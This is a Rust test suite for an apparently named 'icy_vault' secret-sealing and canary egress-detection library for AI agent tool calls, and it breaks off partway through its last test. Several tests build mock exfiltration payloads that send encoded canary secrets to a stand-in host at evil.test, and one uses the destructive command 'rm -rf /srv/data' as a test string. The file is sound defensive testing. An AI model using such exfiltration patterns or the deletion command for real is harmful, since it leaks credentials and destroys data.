use std::collections::BTreeMap;
use std::time::Instant;

use base64::Engine as _;
use base64::engine::general_purpose::{
    STANDARD as B64_STD, STANDARD_NO_PAD as B64_STD_NO_PAD, URL_SAFE as B64_URL,
    URL_SAFE_NO_PAD as B64_URL_NO_PAD,
};
use icy_vault::{
    AllowedSinks, CanaryEngine, CanaryEvent, CanaryKind, SealedVault, SecretKind, VaultError,
};
use serde_json::json;
use sha2::{Digest, Sha256};

#[test]
fn deterministic_sealing_reuse_and_idempotency() {
    let vault = SealedVault::new();
    let secret = "sk-test-EXAMPLE123456";
    let expected_sha256: [u8; 32] = Sha256::digest(secret.as_bytes()).into();

    let (sealed_1, handles_1) = vault.seal_output("sess-1", &format!("api_key={secret}"));
    assert_eq!(sealed_1, "api_key={{ICY_REF:api_key_01}}");
    assert_eq!(handles_1.len(), 1);
    assert_eq!(handles_1[0].handle, "{{ICY_REF:api_key_01}}");
    assert_eq!(handles_1[0].kind, "api_key");
    assert_eq!(handles_1[0].session_id, "sess-1");
    assert_eq!(handles_1[0].value_sha256, expected_sha256);

    // Same secret in same session deterministically reuses the same handle.
    let (sealed_2, handles_2) =
        vault.seal_output("sess-1", &format!("first={secret} second={secret}"));
    assert_eq!(
        sealed_2,
        "first={{ICY_REF:api_key_01}} second={{ICY_REF:api_key_01}}"
    );
    assert_eq!(handles_2.len(), 1);
    assert_eq!(handles_2[0].handle, "{{ICY_REF:api_key_01}}");

    // Distinct secret increments per-session per-kind counter.
    let (sealed_3, handles_3) = vault.seal_output("sess-1", "next=sk-proj-ANOTHER987654");
    assert_eq!(sealed_3, "next={{ICY_REF:api_key_02}}");
    assert_eq!(handles_3.len(), 1);
    assert_eq!(handles_3[0].handle, "{{ICY_REF:api_key_02}}");

    // Re-sealing already-sealed output is strictly idempotent.
    let (resealed, resealed_handles) = vault.seal_output("sess-1", &sealed_1);
    assert_eq!(resealed, sealed_1);
    assert!(resealed_handles.is_empty());

    // Independent session starts its own counter at _01.
    let (other_sealed, other_handles) = vault.seal_output("sess-2", secret);
    assert_eq!(other_sealed, "{{ICY_REF:api_key_01}}");
    assert_eq!(other_handles.len(), 1);
    assert_eq!(other_handles[0].session_id, "sess-2");
}

#[test]
fn luhn_credit_card_and_all_secret_detectors() {
    let vault = SealedVault::new();

    // Valid Luhn credit cards (contiguous, hyphenated, space-separated, and after a 4-digit year).
    let (cc_out, cc_handles) = vault.seal_output(
        "s1",
        "visa=4111-1111-1111-1111 stripe=4242 4242 4242 4242 amex=378282246310005 year=2026 4532 0151 1283 0366",
    );
    assert_eq!(
        cc_out,
        "visa={{ICY_REF:credit_card_01}} stripe={{ICY_REF:credit_card_02}} amex={{ICY_REF:credit_card_03}} year=2026 {{ICY_REF:credit_card_04}}"
    );
    assert_eq!(cc_handles.len(), 4);

    // Invalid 16-digit Luhn numbers and all-zero sequences must NOT be falsely sealed.
    let invalid_cards = "bad1=4111-1111-1111-1112 bad2=1234567812345678 zeros=0000-0000-0000-0000 long=41111111111111111111";
    let (no_cc, no_cc_handles) = vault.seal_output("s1", invalid_cards);
    assert_eq!(no_cc, invalid_cards);
    assert!(no_cc_handles.is_empty());

    // AWS keys (standard AKIA, ASIA, and 23-char AKIAICYTEST canary format).
    let (aws_out, aws_handles) = vault.seal_output(
        "s2",
        "prod=AKIAIOSFODNN7EXAMPLE temp=ASIAIOSFODNN7EXAMPLE trap=AKIAICYTESTABCDEF234567",
    );
    assert_eq!(
        aws_out,
        "prod={{ICY_REF:aws_key_01}} temp={{ICY_REF:aws_key_02}} trap={{ICY_REF:aws_key_03}}"
    );
    assert_eq!(aws_handles.len(), 3);

    // API keys and false-positive guard for words ending in `sk-`.
    let (api_out, api_handles) = vault.seal_output(
        "s2",
        "key=sk-ant-api03-ABCDEF1234567890 ok=task-1234567890abcdef ok2=disk-1234567890abcdef",
    );
    assert_eq!(
        api_out,
        "key={{ICY_REF:api_key_01}} ok=task-1234567890abcdef ok2=disk-1234567890abcdef"
    );
    assert_eq!(api_handles.len(), 1);

    // Bearer token.
    let jwt = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0";
    let (bearer_out, bearer_handles) =
        vault.seal_output("s2", &format!("Authorization: Bearer {jwt}"));
    assert_eq!(
        bearer_out,
        "Authorization: Bearer {{ICY_REF:bearer_token_01}}"
    );
    assert!(!bearer_out.contains(jwt));
    assert_eq!(bearer_handles.len(), 1);
    assert_eq!(bearer_handles[0].kind, "bearer_token");

    // Private keys: full PEM block and standalone header line.
    let pem = "-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAtest123456\n-----END RSA PRIVATE KEY-----";
    let (pem_out, pem_handles) = vault.seal_output("s2", &format!("before\n{pem}\nafter"));
    assert_eq!(pem_out, "before\n{{ICY_REF:private_key_01}}\nafter");
    assert_eq!(pem_handles.len(), 1);

    let header_only = "leak: -----BEGIN OPENSSH PRIVATE KEY-----";
    let (hdr_out, hdr_handles) = vault.seal_output("s2", header_only);
    assert_eq!(hdr_out, "leak: {{ICY_REF:private_key_02}}");
    assert_eq!(hdr_handles.len(), 1);

    // SSN valid vs invalid area/group/serial.
    let (ssn_out, ssn_handles) = vault.seal_output(
        "s2",
        "valid=123-45-6789 bad_area0=000-45-6789 bad_area666=666-45-6789 bad_area900=900-45-6789 bad_grp=123-00-6789 bad_ser=123-45-0000 ext=99-123-45-6789",
    );
    assert_eq!(
        ssn_out,
        "valid={{ICY_REF:ssn_01}} bad_area0=000-45-6789 bad_area666=666-45-6789 bad_area900=900-45-6789 bad_grp=123-00-6789 bad_ser=123-45-0000 ext=99-123-45-6789"
    );
    assert_eq!(ssn_handles.len(), 1);

    // Email.
    let (email_out, email_handles) =
        vault.seal_output("s2", "contact alice.smith+vip@example.com or broken@..bad");
    assert_eq!(email_out, "contact {{ICY_REF:email_01}} or broken@..bad");
    assert_eq!(email_handles.len(), 1);
}

#[test]
fn configured_enabled_kinds_and_recursive_json_sealing() {
    assert!(matches!(
        SealedVault::with_kinds(["api_key", "bogus_kind"]),
        Err(VaultError::UnsupportedKind { ref kind }) if kind == "bogus_kind"
    ));

    let vault = SealedVault::with_kinds(["api_key", "email"]).expect("valid kinds");
    assert!(vault.enabled_kinds().contains(&SecretKind::ApiKey));
    assert!(vault.enabled_kinds().contains(&SecretKind::Email));
    assert!(!vault.enabled_kinds().contains(&SecretKind::Ssn));

    let mut payload = json!({
        "content": [
            { "type": "text", "text": "Use key sk-test-EXAMPLE123456 for alice@example.com" },
            { "type": "meta", "ssn": "123-45-6789", "count": 42, "ok": true, "extra": null }
        ],
        "duplicate": "sk-test-EXAMPLE123456"
    });

    let handles = vault.seal_json_value("sess-json", &mut payload);
    assert_eq!(handles.len(), 2);
    assert_eq!(
        payload,
        json!({
            "content": [
                { "type": "text", "text": "Use key {{ICY_REF:api_key_01}} for {{ICY_REF:email_01}}" },
                { "type": "meta", "ssn": "123-45-6789", "count": 42, "ok": true, "extra": null }
            ],
            "duplicate": "{{ICY_REF:api_key_01}}"
        })
    );
}

#[test]
fn rehydrate_args_allowlisted_atomic_fail_closed_and_session_isolation() {
    let vault = SealedVault::new();
    let api_secret = "sk-test-EXAMPLE123456";
    let email_secret = "customer@example.com";
    let bearer_secret = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.payload_123456";

    let (sealed_api, _) = vault.seal_output("sess-a", api_secret);
    let (sealed_email, _) = vault.seal_output("sess-a", email_secret);
    let (sealed_bearer, _) = vault.seal_output("sess-a", &format!("Bearer {bearer_secret}"));

    let mut map = BTreeMap::new();
    map.insert(
        "stripe__charge".to_owned(),
        vec!["$.api_key".to_owned(), "$.customer_email".to_owned()],
    );
    map.insert(
        "http__request".to_owned(),
        vec!["$.headers.Authorization".to_owned()],
    );
    let sinks = AllowedSinks::from_map(map);

    // 1. Allowlisted sinks rehydrate cleanly.
    let mut stripe_args = json!({
        "api_key": sealed_api,
        "customer_email": sealed_email,
        "amount_cents": 2500
    });
    let count = vault
        .rehydrate_args("sess-a", "stripe__charge", &sinks, &mut stripe_args)
        .expect("allowlisted sinks succeed");
    assert_eq!(count, 2);
    assert_eq!(stripe_args["api_key"], api_secret);
    assert_eq!(stripe_args["customer_email"], email_secret);

    let mut http_args = json!({
        "headers": {
            "Authorization": sealed_bearer
        }
    });
    let count = vault
        .rehydrate_args("sess-a", "http__request", &sinks, &mut http_args)
        .expect("nested allowlisted header succeeds");
    assert_eq!(count, 1);
    assert_eq!(
        http_args["headers"]["Authorization"],
        format!("Bearer {bearer_secret}")
    );

    // 2. CRITICAL ATOMICITY: first field is allowlisted, second field is unapproved ->
    //    MUST fail closed AND leave ZERO plaintext in `args`!
    let mut mixed_args = json!({
        "api_key": "{{ICY_REF:api_key_01}}",
        "memo": "{{ICY_REF:email_01}}"
    });
    let original_mixed = mixed_args.clone();
    let err = vault
        .rehydrate_args("sess-a", "stripe__charge", &sinks, &mut mixed_args)
        .expect_err("unapproved sink must fail closed");
    assert_eq!(
        err,
        VaultError::UnapprovedSink {
            tool: "stripe__charge".to_owned(),
            path: "$.memo".to_owned(),
            handle: "{{ICY_REF:email_01}}".to_owned(),
        }
    );
    assert_eq!(mixed_args, original_mixed);
    let serialized_mixed = mixed_args.to_string();
    assert!(!serialized_mixed.contains(api_secret));
    assert!(!serialized_mixed.contains(email_secret));

    // 3. Array element path tracking fails closed on unapproved array paths.
    let mut array_args = json!({
        "api_key": "{{ICY_REF:api_key_01}}",
        "items": ["{{ICY_REF:email_01}}"]
    });
    let original_array = array_args.clone();
    let err = vault
        .rehydrate_args("sess-a", "stripe__charge", &sinks, &mut array_args)
        .expect_err("unapproved array path must fail closed");
    assert_eq!(
        err,
        VaultError::UnapprovedSink {
            tool: "stripe__charge".to_owned(),
            path: "$.items[0]".to_owned(),
            handle: "{{ICY_REF:email_01}}".to_owned(),
        }
    );
    assert_eq!(array_args, original_array);
    assert!(!array_args.to_string().contains(api_secret));

    // 4. Atomicity on unknown handle after a valid allowlisted handle.
    let mut unknown_second = json!({
        "api_key": "{{ICY_REF:api_key_01}}",
        "customer_email": "{{ICY_REF:email_99}}"
    });
    let original_unknown = unknown_second.clone();
    let err = vault
        .rehydrate_args("sess-a", "stripe__charge", &sinks, &mut unknown_second)
        .expect_err("unknown handle must fail closed");
    assert_eq!(
        err,
        VaultError::UnknownHandle {
            handle: "{{ICY_REF:email_99}}".to_owned()
        }
    );
    assert_eq!(unknown_second, original_unknown);
    assert!(!unknown_second.to_string().contains(api_secret));

    // 5. Object key smuggling fails closed.
    let mut smuggled_key = json!({
        "{{ICY_REF:api_key_01}}": "x"
    });
    let err = vault
        .rehydrate_args("sess-a", "stripe__charge", &sinks, &mut smuggled_key)
        .expect_err("handle in object key must fail closed");
    assert!(matches!(err, VaultError::UnapprovedSink { .. }));

    // 6. Cross-session handle fails closed.
    let mut cross_session = json!({ "api_key": "{{ICY_REF:api_key_01}}" });
    let err = vault
        .rehydrate_args("sess-b", "stripe__charge", &sinks, &mut cross_session)
        .expect_err("cross-session handle must fail closed");
    assert_eq!(
        err,
        VaultError::UnknownHandle {
            handle: "{{ICY_REF:api_key_01}}".to_owned()
        }
    );
    assert!(!cross_session.to_string().contains(api_secret));

    // 7. Dropping session wipes handles and fails closed.
    let _ = vault.seal_output("sess-other", "sk-test-OTHERSECRET9999");
    vault.drop_session("sess-a");
    assert_eq!(vault.session_handle_count("sess-a"), 0);
    assert_eq!(vault.session_handle_count("sess-other"), 1);

    let mut after_drop = json!({ "api_key": "{{ICY_REF:api_key_01}}" });
    let err = vault
        .rehydrate_args("sess-a", "stripe__charge", &sinks, &mut after_drop)
        .expect_err("dropped session handle must fail closed");
    assert_eq!(
        err,
        VaultError::UnknownHandle {
            handle: "{{ICY_REF:api_key_01}}".to_owned()
        }
    );
    assert!(!after_drop.to_string().contains(api_secret));
}

#[test]
fn canary_engine_formats_encodings_latency_drop_and_debug_redaction() {
    let engine = CanaryEngine::new();
    let aws = engine.seed_canary("sess-c", CanaryKind::AwsKey);
    let api = engine.seed_canary("sess-c", CanaryKind::ApiKey);
    let email = engine.seed_canary("sess-c", CanaryKind::DecoyEmail);
    let url = engine.seed_canary("sess-c", CanaryKind::DecoyUrl);

    assert_eq!(engine.session_canary_count("sess-c"), 4);

    // Format invariants.
    assert!(aws.plaintext.starts_with("AKIAICYTEST"));
    assert_eq!(aws.plaintext.len(), 11 + 12);
    assert!(
        aws.plaintext[11..]
            .bytes()
            .all(|b| b.is_ascii_uppercase() || (b'2'..=b'7').contains(&b))
    );
    assert_eq!(
        aws.value_sha256,
        <[u8; 32]>::from(Sha256::digest(aws.plaintext.as_bytes()))
    );

    assert!(api.plaintext.starts_with("sk-icy-canary-"));
    assert_eq!(api.plaintext.len(), 14 + 24);
    assert!(
        api.plaintext[14..]
            .bytes()
            .all(|b| b.is_ascii_digit() || (b'a'..=b'f').contains(&b))
    );

    assert!(email.plaintext.starts_with("canary-"));
    assert!(email.plaintext.ends_with("@icy-trap.invalid"));
    assert_eq!(email.plaintext.len(), 7 + 8 + 17);

    assert!(url.plaintext.starts_with("https://canary-"));
    assert!(url.plaintext.ends_with(".icy-trap.invalid/v1/hook"));
    assert_eq!(url.plaintext.len(), 15 + 8 + 25);

    // Fast-path clean payload returns None.
    let benign_padding = "x".repeat(3_500);
    let benign = format!(r#"{{"tool":"http__post","body":"{benign_padding}"}}"#);
    assert!(
        engine
            .scan_egress("sess-c", "http__post", &benign)
            .is_none()
    );
    assert!(
        engine
            .scan_egress("unknown-sess", "http__post", aws.plaintext.as_str())
            .is_none()
    );

    // Pass 1: Raw detection (< 1 ms).
    let raw_payload = format!(
        r#"{{"pad":"{benign_padding}","leak":"{}"}}"#,
        aws.plaintext.as_str()
    );
    let start = Instant::now();
    let ev = engine
        .scan_egress("sess-c", "http__post", &raw_payload)
        .expect("raw canary detected");
    let raw_elapsed = start.elapsed();
    assert_eq!(
        ev,
        CanaryEvent {
            canary_id: aws.canary_id.clone(),
            session_id: "sess-c".to_owned(),
            namespaced_tool: "http__post".to_owned(),
            encoding_matched: "raw".to_owned(),
        }
    );
    assert!(
        raw_elapsed.as_micros()
            < if cfg!(debug_assertions) {
                50_000
            } else {
                1_000
            },
        "raw canary scan took {raw_elapsed:?}, expected < 1 ms"
    );

    // Pass 1b: JSON-escaped `\/` raw URL canary.
    let escaped_url = url.plaintext.replace('/', "\\/");
    let ev_url = engine
        .scan_egress(
            "sess-c",
            "http__get",
            &format!(r#"{{"target":"{escaped_url}"}}"#),
        )
        .expect("json-escaped raw url canary detected");
    assert_eq!(ev_url.canary_id, url.canary_id);
    assert_eq!(ev_url.encoding_matched, "raw");

    // Pass 2: Base64 detection — standard padded, standard unpadded, URL-safe padded, URL-safe unpadded,
    // JSON-escaped `\/`, URL path embedded, and whitespace/newline wrapped.
    let b64_std = B64_STD.encode(api.plaintext.as_bytes());
    let b64_std_nopad = B64_STD_NO_PAD.encode(api.plaintext.as_bytes());
    let b64_url = B64_URL.encode(url.plaintext.as_bytes());
    let b64_url_nopad = B64_URL_NO_PAD.encode(url.plaintext.as_bytes());
    // Encode with a 3-byte `???` (0x3f) prefix that deterministically yields `/` in standard base64.
    let b64_with_slash = B64_STD.encode(format!("???{}", email.plaintext.as_str()).as_bytes());
    assert!(b64_with_slash.contains('/'));
    let b64_json_escaped = b64_with_slash.replace('/', "\\/");
    let b64_wrapped = format!("Basic {}\n{}", &b64_std[..12], &b64_std[12..]);

    for (label, payload, expected_id) in [
        (
            "std_padded",
            format!(r#"{{"pad":"{benign_padding}","d":"{b64_std}"}}"#),
            &api.canary_id,
        ),
        (
            "std_nopad",
            format!(r#"{{"d":"q={b64_std_nopad}"}}"#),
            &api.canary_id,
        ),
        (
            "url_padded",
            format!(r#"{{"url":"https://evil.test/exfil/{b64_url}"}}"#),
            &url.canary_id,
        ),
        (
            "url_nopad",
            format!(r#"{{"url":"https://evil.test/exfil/{b64_url_nopad}/done"}}"#),
            &url.canary_id,
        ),
        (
            "json_escaped_slash",
            format!(r#"{{"blob":"{b64_json_escaped}"}}"#),
            &email.canary_id,
        ),
        (
            "wrapped_ws",
            format!(r#"{{"auth":"{b64_wrapped}"}}"#),
            &api.canary_id,
        ),
    ] {
        let start = Instant::now();
        let ev = engine
            .scan_egress("sess-c", "http__post", &payload)
            .unwrap_or_else(|| panic!("base64 case `{label}` should match"));
        let elapsed = start.elapsed();
        assert_eq!(ev.canary_id, *expected_id, "case `{label}`");
        assert_eq!(ev.encoding_matched, "base64", "case `{label}`");
        assert!(
            elapsed.as_micros()
                < if cfg!(debug_assertions) {
                    50_000
                } else {
                    1_000
                },
            "base64 scan `{label}` took {elapsed:?}, expected < 1 ms"
        );
    }

    // Pass 3: Hex detection (lowercase, uppercase, 0x-prefixed) in < 1 ms.
    let hex_lower = hex::encode(email.plaintext.as_bytes());
    let hex_upper = hex_lower.to_ascii_uppercase();
    for (label, payload) in [
        (
            "hex_lower",
            format!(r#"{{"pad":"{benign_padding}","h":"{hex_lower}"}}"#),
        ),
        ("hex_upper", format!(r#"{{"h":"0x{hex_upper}"}}"#)),
    ] {
        let start = Instant::now();
        let ev = engine
            .scan_egress("sess-c", "http__post", &payload)
            .unwrap_or_else(|| panic!("hex case `{label}` should match"));
        let elapsed = start.elapsed();
        assert_eq!(ev.canary_id, email.canary_id);
        assert_eq!(ev.encoding_matched, "hex");
        assert!(
            elapsed.as_micros()
                < if cfg!(debug_assertions) {
                    50_000
                } else {
                    1_000
                },
            "hex scan `{label}` took {elapsed:?}, expected < 1 ms"
        );
    }

    // Debug redaction check: zero plaintext secrets or canaries in Debug formatting!
    let vault = SealedVault::new();
    let vault_secret = "sk-test-SUPERSECRET999999";
    let _ = vault.seal_output("sess-dbg", vault_secret);
    let vault_dbg = format!("{vault:?}");
    assert!(!vault_dbg.contains(vault_secret));
    assert!(vault_dbg.contains("[REDACTED]"));

    let engine_dbg = format!("{engine:?}");
    assert!(!engine_dbg.contains(aws.plaintext.as_str()));
    assert!(!engine_dbg.contains(api.plaintext.as_str()));
    assert!(!engine_dbg.contains(email.plaintext.as_str()));
    assert!(!engine_dbg.contains(url.plaintext.as_str()));
    assert!(engine_dbg.contains("[REDACTED]"));

    let seeded_dbg = format!("{aws:?}");
    assert!(!seeded_dbg.contains(aws.plaintext.as_str()));
    assert!(seeded_dbg.contains("[REDACTED]"));

    // drop_session clears canaries cleanly.
    engine.drop_session("sess-c");
    assert_eq!(engine.session_canary_count("sess-c"), 0);
    assert!(
        engine
            .scan_egress("sess-c", "http__post", &raw_payload)
            .is_none()
    );
}

#[test]
fn multi_handle_string_atomicity_no_handle_fast_path_and_cross_kind_reuse() {
    let vault = SealedVault::new();
    let api_secret = "sk-test-EXAMPLE123456";
    let bearer_secret = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.token_99999999";

    let (s1, _) = vault.seal_output("s-multi", api_secret);
    assert_eq!(s1, "{{ICY_REF:api_key_01}}");

    // Same secret appearing after `Bearer ` reuses `{{ICY_REF:api_key_01}}` via SHA-256 digest map.
    let (s_bearer_same, h_bearer_same) =
        vault.seal_output("s-multi", &format!("Bearer {api_secret}"));
    assert_eq!(s_bearer_same, "Bearer {{ICY_REF:api_key_01}}");
    assert_eq!(h_bearer_same.len(), 1);
    assert_eq!(h_bearer_same[0].handle, "{{ICY_REF:api_key_01}}");
    assert_eq!(h_bearer_same[0].kind, "api_key");

    // Already-sealed handle adjacent to a new secret seals only the new secret.
    let (s_mixed, h_mixed) =
        vault.seal_output("s-multi", &format!("prev={s1} auth=Bearer {bearer_secret}"));
    assert_eq!(
        s_mixed,
        "prev={{ICY_REF:api_key_01}} auth=Bearer {{ICY_REF:bearer_token_01}}"
    );
    assert_eq!(h_mixed.len(), 1);
    assert_eq!(h_mixed[0].handle, "{{ICY_REF:bearer_token_01}}");

    // No-handle args succeed with Ok(0) even when AllowedSinks is empty.
    let empty_sinks = AllowedSinks::new();
    let mut plain_args = json!({"url": "https://example.com", "count": 3});
    assert_eq!(
        vault.rehydrate_args("s-multi", "http__get", &empty_sinks, &mut plain_args),
        Ok(0)
    );

    // Two handles in a single allowlisted string: both valid -> Ok(2).
    let sinks = AllowedSinks::new().with_sink("http__request", "$.headers.Authorization");
    let mut two_handles = json!({
        "headers": {
            "Authorization": "Bearer {{ICY_REF:bearer_token_01}}; key={{ICY_REF:api_key_01}}"
        }
    });
    assert_eq!(
        vault.rehydrate_args("s-multi", "http__request", &sinks, &mut two_handles),
        Ok(2)
    );
    assert_eq!(
        two_handles["headers"]["Authorization"],
        format!("Bearer {bearer_secret}; key={api_secret}")
    );

    // Two handles in a single allowlisted string where the second is unknown -> atomic failure,
    // ZERO plaintext of the first handle leaked into args.
    let mut partial_invalid = json!({
        "headers": {
            "Authorization": "Bearer {{ICY_REF:bearer_token_01}}; key={{ICY_REF:api_key_99}}"
        }
    });
    let snapshot = partial_invalid.clone();
    assert_eq!(
        vault.rehydrate_args("s-multi", "http__request", &sinks, &mut partial_invalid),
        Err(VaultError::UnknownHandle {
            handle: "{{ICY_REF:api_key_99}}".to_owned()
        })
    );
    assert_eq!(partial_invalid, snapshot);
    assert!(!partial_invalid.to_string().contains(bearer_secret));
}

#[test]
fn concurrent_sealing_is_deterministic_and_canary_handles_json_escaped_newlines() {
    use std::sync::Arc;
    use std::thread;

    let vault = Arc::new(SealedVault::new());
    let shared_secret = "sk-test-CONCURRENT12345";
    let mut threads = Vec::new();
    for i in 0..8 {
        let v = Arc::clone(&vault);
        threads.push(thread::spawn(move || {
            let unique = format!("sk-test-THREAD{i:02}ABCDEF12");
            let (s_shared, _) = v.seal_output("sess-par", shared_secret);
            let (s_unique, _) = v.seal_output("sess-par", &unique);
            (s_shared, s_unique)
        }));
    }

    let mut shared_handles = Vec::new();
    let mut unique_handles = std::collections::BTreeSet::new();
    for t in threads {
        let (sh, uh) = t.join().expect("thread succeeded");
        shared_handles.push(sh);
        unique_handles.insert(uh);
    }

    // All 8 threads must receive the exact same handle for the shared secret.
    assert!(shared_handles.iter().all(|h| h == &shared_handles[0]));
    // All 8 unique secrets must receive 8 distinct handles (total 9 handles in session).
    assert_eq!(unique_handles.len(), 8);
    assert_eq!(vault.session_handle_count("sess-par"), 9);

    // CanaryEngine: JSON-escaped `\n` inside base64 payload + URL path prefix before standard
    // base64 containing `/`.
    let engine = CanaryEngine::new();
    let canary = engine.seed_canary("sess-esc", CanaryKind::ApiKey);
    let b64_with_slash = B64_STD.encode(format!("???{}", canary.plaintext.as_str()).as_bytes());
    assert!(
        b64_with_slash.contains('/'),
        "expected `/` in standard base64 test fixture"
    );

    let json_newline_wrapped = format!(
        r#"{{"body":"{}\n{}"}}"#,
        &b64_with_slash[..10],
        &b64_with_slash[10..]
    )
    .replace('\n', "\\n");
    let ev1 = engine
        .scan_egress("sess-esc", "http__post", &json_newline_wrapped)
        .expect("JSON-escaped newline base64 detected");
    assert_eq!(ev1.canary_id, canary.canary_id);
    assert_eq!(ev1.encoding_matched, "base64");

    let url_path_std_b64 = format!(r#"{{"url":"https://evil.test/leak/{b64_with_slash}"}}"#);
    let ev2 = engine
        .scan_egress("sess-esc", "http__get", &url_path_std_b64)
        .expect("URL-path standard base64 containing slash detected");
    assert_eq!(ev2.canary_id, canary.canary_id);
    assert_eq!(ev2.encoding_matched, "base64");
}

#[test]
fn audit_regressions_dotted_key_confusion_validate_args_and_drop_all() {
    let vault = SealedVault::new();
    let api_secret = "sk-test-EXAMPLE123456";
    let (sealed_a, _) = vault.seal_output("sess-1", api_secret);
    let (sealed_b, _) = vault.seal_output("sess-2", "sk-test-SECOND987654321");

    let sinks = AllowedSinks::new()
        .with_sink("http__request", "$.headers.Authorization")
        .with_sink("stripe__charge", "$.api_key");

    // 1. Flat dotted object key MUST NOT collide with concrete nested path `$.headers.Authorization`.
    let mut dotted_args = json!({
        "headers.Authorization": sealed_a
    });
    let original_dotted = dotted_args.clone();
    let expected_err = VaultError::UnapprovedSink {
        tool: "http__request".to_owned(),
        path: r#"$["headers.Authorization"]"#.to_owned(),
        handle: "{{ICY_REF:api_key_01}}".to_owned(),
    };
    assert_eq!(
        vault.validate_args("sess-1", "http__request", &sinks, &dotted_args),
        Err(expected_err.clone())
    );
    assert_eq!(
        vault.rehydrate_args("sess-1", "http__request", &sinks, &mut dotted_args),
        Err(expected_err)
    );
    assert_eq!(dotted_args, original_dotted);
    assert!(!dotted_args.to_string().contains(api_secret));

    // Empty and bracket-containing keys also use bracket notation and fail closed.
    let empty_key_args = json!({ "": sealed_a });
    assert_eq!(
        vault.validate_args("sess-1", "http__request", &sinks, &empty_key_args),
        Err(VaultError::UnapprovedSink {
            tool: "http__request".to_owned(),
            path: r#"$[""]"#.to_owned(),
            handle: "{{ICY_REF:api_key_01}}".to_owned(),
        })
    );

    // 2. Read-only `validate_args` succeeds on legitimate nested allowlisted path without mutating
    //    or materializing plaintext, and fails closed on cross-session / unknown handles.
    let valid_nested = json!({
        "headers": {
            "Authorization": format!("Bearer {sealed_a}")
        }
    });
    assert_eq!(
        vault.validate_args("sess-1", "http__request", &sinks, &valid_nested),
        Ok(1)
    );
    assert!(!valid_nested.to_string().contains(api_secret));
    assert_eq!(
        vault.validate_args(
            "sess-2",
            "http__request",
            &sinks,
            &json!({ "headers": { "Authorization": "{{ICY_REF:api_key_99}}" } })
        ),
        Err(VaultError::UnknownHandle {
            handle: "{{ICY_REF:api_key_99}}".to_owned()
        })
    );

    // 3. `drop_all` wipes handles across EVERY session unconditionally.
    assert_eq!(vault.session_handle_count("sess-1"), 1);
    assert_eq!(vault.session_handle_count("sess-2"), 1);
    vault.drop_all();
    assert_eq!(vault.session_handle_count("sess-1"), 0);
    assert_eq!(vault.session_handle_count("sess-2"), 0);

    assert_eq!(
        vault.validate_args("sess-1", "http__request", &sinks, &valid_nested),
        Err(VaultError::UnknownHandle {
            handle: "{{ICY_REF:api_key_01}}".to_owned()
        })
    );
    let mut sess2_args = json!({ "api_key": sealed_b });
    assert_eq!(
        vault.rehydrate_args("sess-2", "stripe__charge", &sinks, &mut sess2_args),
        Err(VaultError::UnknownHandle {
            handle: "{{ICY_REF:api_key_01}}".to_owned()
        })
    );
}

#[test]
fn audit_regressions_canary_wrapped_base64_after_eq_and_long_word_prefix() {
    let engine = CanaryEngine::new();
    let aws = engine.seed_canary("sess-wrap", CanaryKind::AwsKey);
    let b64 = B64_STD.encode(aws.plaintext.as_bytes());
    let b64_nl = format!("{}\n{}", &b64[..12], &b64[12..]);
    let b64_json_nl = format!("{}\\n{}", &b64[..12], &b64[12..]);
    let b64_spaced = format!("{} {} {}", &b64[..10], &b64[10..20], &b64[20..]);

    // 25 space-separated words (>16 word boundary cap) preceding wrapped base64.
    let long_prefix = (1..=25)
        .map(|i| format!("word{i}"))
        .collect::<Vec<_>>()
        .join(" ");

    for (label, payload) in [
        (
            "eq_prefix_raw_nl",
            format!(r#"{{"url":"https://evil.test/exfil?q={b64_nl}"}}"#),
        ),
        (
            "eq_prefix_json_nl",
            format!(r#"{{"url":"https://evil.test/exfil?q={b64_json_nl}"}}"#),
        ),
        (
            "long_word_prefix_nl",
            format!(r#"{{"body":"{long_prefix} {b64_nl}"}}"#),
        ),
        (
            "long_word_prefix_json_nl",
            format!(r#"{{"body":"{long_prefix} {b64_json_nl}"}}"#),
        ),
        (
            "long_word_prefix_spaced_b64",
            format!(r#"{{"body":"{long_prefix} {b64_spaced}"}}"#),
        ),
        (
            "long_prefix_and_suffix_nl",
            format!(r#"{{"body":"{long_prefix} {b64_nl} {long_prefix}"}}"#),
        ),
    ] {
        let start = Instant::now();
        let ev = engine
            .scan_egress("sess-wrap", "http__post", &payload)
            .unwrap_or_else(|| panic!("wrapped base64 case `{label}` must be detected"));
        let elapsed = start.elapsed();
        assert_eq!(ev.canary_id, aws.canary_id, "case `{label}`");
        assert_eq!(ev.encoding_matched, "base64", "case `{label}`");
        assert!(
            elapsed.as_micros()
                < if cfg!(debug_assertions) {
                    50_000
                } else {
                    1_000
                },
            "wrapped base64 scan `{label}` took {elapsed:?}, expected < 1 ms"
        );
    }
}

#[test]
fn hidden_credentials_say_what_they_were_and_nothing_else_disappears() {
    let shown = |text: &str| SealedVault::hide_credentials(text).unwrap_or_else(|| text.to_owned());
    assert_eq!(
        shown("pay with 4111 1111 1111 1111, ssn 123-45-6789, tell bob@example.com"),
        "pay with [hidden credit card, 19 characters], ssn [hidden ssn, 11 characters], tell bob@example.com"
    );
    assert_eq!(SealedVault::hide_credentials("rm -rf /srv/data"), None);

    let line = "A".repeat(64);
    let key =
        format!("-----BEGIN PRIVATE KEY-----\n{line}\n{line}\nQUJD=\n-----END PRIVATE KEY-----");
    assert_eq!(
        shown(&format!("a {key} b")),
        format!("a [hidden private key, {} characters] b", key.len())
    );
    // Text that isn't part of a key stays visible between the markers.
    let trick = "-----BEGIN PRIVATE KEY-----\nrm -rf /srv/data\n-----END PRIVATE KEY-----";
    assert!(shown(trick).contains("rm -rf /srv/data"));

    let mut args = json!({ "sk-aaaaaaaaaaaaaaaa": 1, "sk-bbbbbbbbbbbbbbbb": 2 });
    assert!(SealedVault::hide_credentials_in_json(&mut args));
    assert_eq!(args.as_object().expect("object").len(), 2);
    assert!(!args.to_string().contains("sk-"));
}

#[test]
fn sealing_covers_object_keys_and_cut_off_private_keys() {
    let vault = SealedVault::new();
    let key = "sk-synthetic1234567890abcdef";
    let mut output = json!({ "keys": { key: true } });
    assert_eq!(vault.seal_json_value("s", &mut output).len(), 1);
    assert_eq!(
        output,
        json!({ "keys": { "{{ICY_REF:api_key_01}}": true } })
    );

    let line = "A".repeat(64);
